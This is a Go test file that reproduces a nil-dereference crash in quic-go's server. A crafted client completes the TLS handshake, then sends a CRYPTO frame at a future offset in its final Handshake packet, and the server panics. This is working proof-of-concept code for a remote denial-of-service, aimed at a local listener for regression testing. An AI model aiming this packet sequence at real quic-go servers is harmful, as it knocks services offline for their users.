package bug1

import (
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"fmt"
	"io"
	"math/big"
	"net"
	"testing"
	"time"

	quic "github.com/quic-go/quic-go"
	"github.com/quic-go/quic-go/internal/handshake"
	"github.com/quic-go/quic-go/internal/protocol"
	"github.com/quic-go/quic-go/internal/utils"
	"github.com/quic-go/quic-go/internal/wire"
)

const bug1ALPN = "bug1-repro"

// TestNetworkTrigger_ConnectionCloseNilDeref reproduces bug 1 using only
// authenticated packets delivered to a normal quic-go UDP listener. The peer
// completes TLS, then puts one future-offset CRYPTO frame in the same Handshake
// packet as its final TLS bytes. Handshake confirmation drops the Handshake
// packet-number space, but finishing the gapped CRYPTO stream fails before the
// Handshake sealer is discarded. Packing the resulting CONNECTION_CLOSE then
// dereferences the dropped packet-number space.
func TestNetworkTrigger_ConnectionCloseNilDeref(t *testing.T) {
	serverSocket, err := net.ListenUDP("udp4", &net.UDPAddr{IP: net.IPv4(127, 0, 0, 1)})
	if err != nil {
		t.Fatal(err)
	}
	defer serverSocket.Close()

	listener, err := quic.Listen(serverSocket, &tls.Config{
		Certificates: []tls.Certificate{generateBug1Certificate(t)},
		MinVersion:   tls.VersionTLS13,
		NextProtos:   []string{bug1ALPN},
	}, nil)
	if err != nil {
		t.Fatal(err)
	}
	defer listener.Close()

	clientSocket, err := net.ListenUDP("udp4", &net.UDPAddr{IP: net.IPv4(127, 0, 0, 1)})
	if err != nil {
		t.Fatal(err)
	}
	defer clientSocket.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()
	peer := newBug1Peer(clientSocket, listener.Addr())
	defer peer.Close()
	if err := peer.Trigger(ctx); err != nil {
		t.Fatal(err)
	}

	// On a vulnerable revision the server's connection goroutine panics before
	// this timer expires. A fixed revision simply handles the peer's error.
	time.Sleep(100 * time.Millisecond)
}

type bug1Peer struct {
	conn       net.PacketConn
	serverAddr net.Addr
	version    protocol.Version

	origDestConnID protocol.ConnectionID
	clientConnID   protocol.ConnectionID
	serverConnID   protocol.ConnectionID

	crypto                handshake.CryptoSetup
	initialOpener         handshake.LongHeaderOpener
	initialPacketNumber   protocol.PacketNumber
	handshakePacketNumber protocol.PacketNumber
	initialWriteOffset    protocol.ByteCount
	handshakeWriteOffset  protocol.ByteCount
	initialReadOffset     protocol.ByteCount
	handshakeReadOffset   protocol.ByteCount
}

func newBug1Peer(conn net.PacketConn, serverAddr net.Addr) *bug1Peer {
	origDestConnID := protocol.ParseConnectionID([]byte{0xd1, 1, 2, 3, 4, 5, 6, 7})
	clientConnID := protocol.ParseConnectionID([]byte{0xc1, 1, 2, 3, 4, 5, 6, 7})
	version := protocol.Version1
	_, initialOpener := handshake.NewInitialAEAD(origDestConnID, protocol.PerspectiveClient, version)
	tlsConf := &tls.Config{
		InsecureSkipVerify: true, // the test server uses a generated certificate
		MinVersion:         tls.VersionTLS13,
		NextProtos:         []string{bug1ALPN},
		ServerName:         "localhost",
	}
	peer := &bug1Peer{
		conn:           conn,
		serverAddr:     serverAddr,
		version:        version,
		origDestConnID: origDestConnID,
		clientConnID:   clientConnID,
		serverConnID:   origDestConnID,
		initialOpener:  initialOpener,
	}
	peer.crypto = handshake.NewCryptoSetupClient(
		origDestConnID,
		&wire.TransportParameters{
			MaxIdleTimeout:            time.Second,
			MaxUDPPayloadSize:         protocol.MinInitialPacketSize,
			MaxAckDelay:               protocol.DefaultMaxAckDelay,
			AckDelayExponent:          protocol.DefaultAckDelayExponent,
			InitialSourceConnectionID: clientConnID,
			ActiveConnectionIDLimit:   2,
			MaxDatagramFrameSize:      protocol.InvalidByteCount,
		},
		tlsConf,
		false,
		&utils.RTTStats{},
		nil,
		utils.DefaultLogger.WithPrefix("bug1-peer"),
		version,
	)
	return peer
}

func (p *bug1Peer) Close() {
	_ = p.crypto.Close()
}

func (p *bug1Peer) Trigger(ctx context.Context) error {
	if err := p.crypto.StartHandshake(ctx); err != nil {
		return fmt.Errorf("starting TLS handshake: %w", err)
	}
	triggerSent, err := p.sendPendingCrypto()
	if err != nil {
		return err
	}
	if triggerSent {
		return fmt.Errorf("unexpected Handshake data in first TLS flight")
	}

	for {
		datagram, err := p.readDatagram(ctx)
		if err != nil {
			return err
		}
		if err := p.handleServerDatagram(datagram); err != nil {
			return err
		}
		triggerSent, err = p.sendPendingCrypto()
		if err != nil {
			return err
		}
		if triggerSent {
			return nil
		}
	}
}

func (p *bug1Peer) sendPendingCrypto() (bool, error) {
	triggerSent := false
	for {
		event := p.crypto.NextEvent()
		switch event.Kind {
		case handshake.EventNoEvent:
			return triggerSent, nil
		case handshake.EventWriteInitialData:
			if err := p.sendCryptoData(protocol.EncryptionInitial, event.Data, false); err != nil {
				return false, err
			}
		case handshake.EventWriteHandshakeData:
			if _, err := p.crypto.Get1RTTSealer(); err != nil {
				return false, fmt.Errorf("final Handshake data emitted before 1-RTT keys: %w", err)
			}
			if err := p.sendCryptoData(protocol.EncryptionHandshake, event.Data, true); err != nil {
				return false, err
			}
			triggerSent = true
		}
	}
}

func (p *bug1Peer) sendCryptoData(encLevel protocol.EncryptionLevel, data []byte, addFutureOffset bool) error {
	const maxCryptoChunkSize = 900
	for len(data) > 0 {
		n := min(len(data), maxCryptoChunkSize)
		chunk := data[:n]
		data = data[n:]
		lastChunk := len(data) == 0

		var (
			packetType protocol.PacketType
			offset     *protocol.ByteCount
			packetNum  *protocol.PacketNumber
			sealer     handshake.LongHeaderSealer
			minSize    protocol.ByteCount
			err        error
		)
		switch encLevel {
		case protocol.EncryptionInitial:
			packetType = protocol.PacketTypeInitial
			offset = &p.initialWriteOffset
			packetNum = &p.initialPacketNumber
			sealer, _ = handshake.NewInitialAEAD(p.origDestConnID, protocol.PerspectiveClient, p.version)
			minSize = protocol.MinInitialPacketSize
		case protocol.EncryptionHandshake:
			packetType = protocol.PacketTypeHandshake
			offset = &p.handshakeWriteOffset
			packetNum = &p.handshakePacketNumber
			sealer, err = p.crypto.GetHandshakeSealer()
			if err != nil {
				return fmt.Errorf("getting Handshake sealer: %w", err)
			}
		default:
			return fmt.Errorf("unexpected encryption level: %s", encLevel)
		}

		framePayload, err := (&wire.CryptoFrame{Offset: *offset, Data: chunk}).Append(nil, p.version)
		if err != nil {
			return err
		}
		*offset += protocol.ByteCount(len(chunk))
		if addFutureOffset && lastChunk {
			framePayload, err = (&wire.CryptoFrame{
				Offset: *offset + 1, // leave one byte missing
				Data:   []byte{0xf1},
			}).Append(framePayload, p.version)
			if err != nil {
				return err
			}
		}

		packet := sealBug1LongHeaderPacket(
			p.version,
			packetType,
			p.serverConnID,
			p.clientConnID,
			*packetNum,
			framePayload,
			sealer,
			minSize,
		)
		(*packetNum)++
		if _, err := p.conn.WriteTo(packet, p.serverAddr); err != nil {
			return fmt.Errorf("sending %s packet: %w", encLevel, err)
		}
	}
	return nil
}

func (p *bug1Peer) readDatagram(ctx context.Context) ([]byte, error) {
	deadline, ok := ctx.Deadline()
	if !ok {
		deadline = time.Now().Add(2 * time.Second)
	}
	if err := p.conn.SetReadDeadline(deadline); err != nil {
		return nil, err
	}
	buf := make([]byte, 64*1024)
	n, _, err := p.conn.ReadFrom(buf)
	if err != nil {
		return nil, fmt.Errorf("reading server flight: %w", err)
	}
	return buf[:n], nil
}

func (p *bug1Peer) handleServerDatagram(datagram []byte) error {
	rest := datagram
	for len(rest) > 0 {
		if !wire.IsLongHeaderPacket(rest[0]) {
			return nil
		}
		hdr, packet, next, err := wire.ParsePacket(rest)
		if err != nil {
			return fmt.Errorf("parsing server packet: %w", err)
		}
		switch hdr.Type {
		case protocol.PacketTypeInitial:
			if hdr.SrcConnectionID.Len() > 0 {
				p.serverConnID = hdr.SrcConnectionID
			}
			_, payload, err := openBug1LongHeaderPacket(p.initialOpener, hdr, append([]byte(nil), packet...))
			if err != nil {
				return fmt.Errorf("opening server Initial: %w", err)
			}
			if err := p.handleCryptoPayload(payload, protocol.EncryptionInitial, &p.initialReadOffset); err != nil {
				return err
			}
		case protocol.PacketTypeHandshake:
			opener, err := p.crypto.GetHandshakeOpener()
			if err != nil {
				return fmt.Errorf("getting Handshake opener: %w", err)
			}
			_, payload, err := openBug1LongHeaderPacket(opener, hdr, append([]byte(nil), packet...))
			if err != nil {
				return fmt.Errorf("opening server Handshake: %w", err)
			}
			if err := p.handleCryptoPayload(payload, protocol.EncryptionHandshake, &p.handshakeReadOffset); err != nil {
				return err
			}
		}
		rest = next
	}
	return nil
}

func (p *bug1Peer) handleCryptoPayload(payload []byte, encLevel protocol.EncryptionLevel, readOffset *protocol.ByteCount) error {
	data, err := bug1CryptoDataAtOffset(payload, encLevel, p.version, readOffset)
	if err != nil {
		return err
	}
	if len(data) == 0 {
		return nil
	}
	if err := p.crypto.HandleMessage(data, encLevel); err != nil {
		return fmt.Errorf("handling %s TLS data: %w", encLevel, err)
	}
	return nil
}

type bug1CryptoSegment struct {
	offset protocol.ByteCount
	data   []byte
}

func bug1CryptoDataAtOffset(payload []byte, encLevel protocol.EncryptionLevel, version protocol.Version, readOffset *protocol.ByteCount) ([]byte, error) {
	parser := wire.NewFrameParser(true, true, true)
	var segments []bug1CryptoSegment
	for len(payload) > 0 {
		frameType, typeLen, err := parser.ParseType(payload, encLevel)
		if err == io.EOF {
			break
		}
		if err != nil {
			return nil, err
		}
		payload = payload[typeLen:]

		var consumed int
		if frameType.IsAckFrameType() {
			_, consumed, err = parser.ParseAckFrame(frameType, payload, encLevel, version)
		} else {
			var frame wire.Frame
			frame, consumed, err = parser.ParseLessCommonFrame(frameType, payload, version)
			if cryptoFrame, ok := frame.(*wire.CryptoFrame); ok {
				segments = append(segments, bug1CryptoSegment{cryptoFrame.Offset, cryptoFrame.Data})
			}
		}
		if err != nil {
			return nil, err
		}
		payload = payload[consumed:]
	}

	var data []byte
	for {
		progress := false
		for _, segment := range segments {
			end := segment.offset + protocol.ByteCount(len(segment.data))
			if segment.offset > *readOffset || end <= *readOffset {
				continue
			}
			data = append(data, segment.data[int(*readOffset-segment.offset):]...)
			*readOffset = end
			progress = true
		}
		if !progress {
			return data, nil
		}
	}
}

func sealBug1LongHeaderPacket(
	version protocol.Version,
	packetType protocol.PacketType,
	dcid, scid protocol.ConnectionID,
	packetNumber protocol.PacketNumber,
	framePayload []byte,
	sealer handshake.LongHeaderSealer,
	minSize protocol.ByteCount,
) []byte {
	hdr := &wire.ExtendedHeader{
		Header: wire.Header{
			Type:             packetType,
			Version:          version,
			DestConnectionID: dcid,
			SrcConnectionID:  scid,
		},
		PacketNumber:    packetNumber,
		PacketNumberLen: protocol.PacketNumberLen4,
	}
	for {
		hdr.Length = protocol.ByteCount(4 + len(framePayload) + sealer.Overhead())
		header, err := hdr.Append(nil, version)
		if err != nil {
			panic(err)
		}
		packetLen := protocol.ByteCount(len(header) + len(framePayload) + sealer.Overhead())
		if packetLen >= minSize {
			break
		}
		framePayload = append(framePayload, make([]byte, int(minSize-packetLen))...)
	}

	hdr.Length = protocol.ByteCount(4 + len(framePayload) + sealer.Overhead())
	data, err := hdr.Append(nil, version)
	if err != nil {
		panic(err)
	}
	payloadOffset := len(data)
	data = append(data, framePayload...)
	if cap(data)-len(data) < sealer.Overhead() {
		expanded := make([]byte, len(data), len(data)+sealer.Overhead())
		copy(expanded, data)
		data = expanded
	}
	sealed := sealer.Seal(data[payloadOffset:payloadOffset], data[payloadOffset:], packetNumber, data[:payloadOffset])
	data = data[:payloadOffset+len(sealed)]

	pnOffset := payloadOffset - int(hdr.PacketNumberLen)
	sealer.EncryptHeader(data[pnOffset+4:pnOffset+4+16], &data[0], data[pnOffset:payloadOffset])
	return data
}

func openBug1LongHeaderPacket(opener handshake.LongHeaderOpener, hdr *wire.Header, packet []byte) (*wire.ExtendedHeader, []byte, error) {
	hdrLen := hdr.ParsedLen()
	if protocol.ByteCount(len(packet)) < hdrLen+4+16 {
		return nil, nil, io.ErrUnexpectedEOF
	}
	origPNBytes := append([]byte(nil), packet[hdrLen:hdrLen+4]...)
	opener.DecryptHeader(packet[hdrLen+4:hdrLen+4+16], &packet[0], packet[hdrLen:hdrLen+4])
	extHdr, err := hdr.ParseExtended(packet)
	if err != nil && err != wire.ErrInvalidReservedBits {
		return nil, nil, err
	}
	if extHdr.PacketNumberLen != protocol.PacketNumberLen4 {
		copy(packet[extHdr.ParsedLen():hdrLen+4], origPNBytes[int(extHdr.PacketNumberLen):])
	}
	packetNumber := opener.DecodePacketNumber(extHdr.PacketNumber, extHdr.PacketNumberLen)
	extHdr.PacketNumber = packetNumber
	payloadOffset := extHdr.ParsedLen()
	decrypted, openErr := opener.Open(packet[payloadOffset:payloadOffset], packet[payloadOffset:], packetNumber, packet[:payloadOffset])
	if openErr != nil {
		return nil, nil, openErr
	}
	return extHdr, decrypted, err
}

func generateBug1Certificate(t testing.TB) tls.Certificate {
	t.Helper()
	_, privateKey, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	template := x509.Certificate{
		SerialNumber: big.NewInt(1),
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature,
		ExtKeyUsage:  []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
	}
	certDER, err := x509.CreateCertificate(rand.Reader, &template, &template, privateKey.Public(), privateKey)
	if err != nil {
		t.Fatal(err)
	}
	return tls.Certificate{Certificate: [][]byte{certDER}, PrivateKey: privateKey}
}
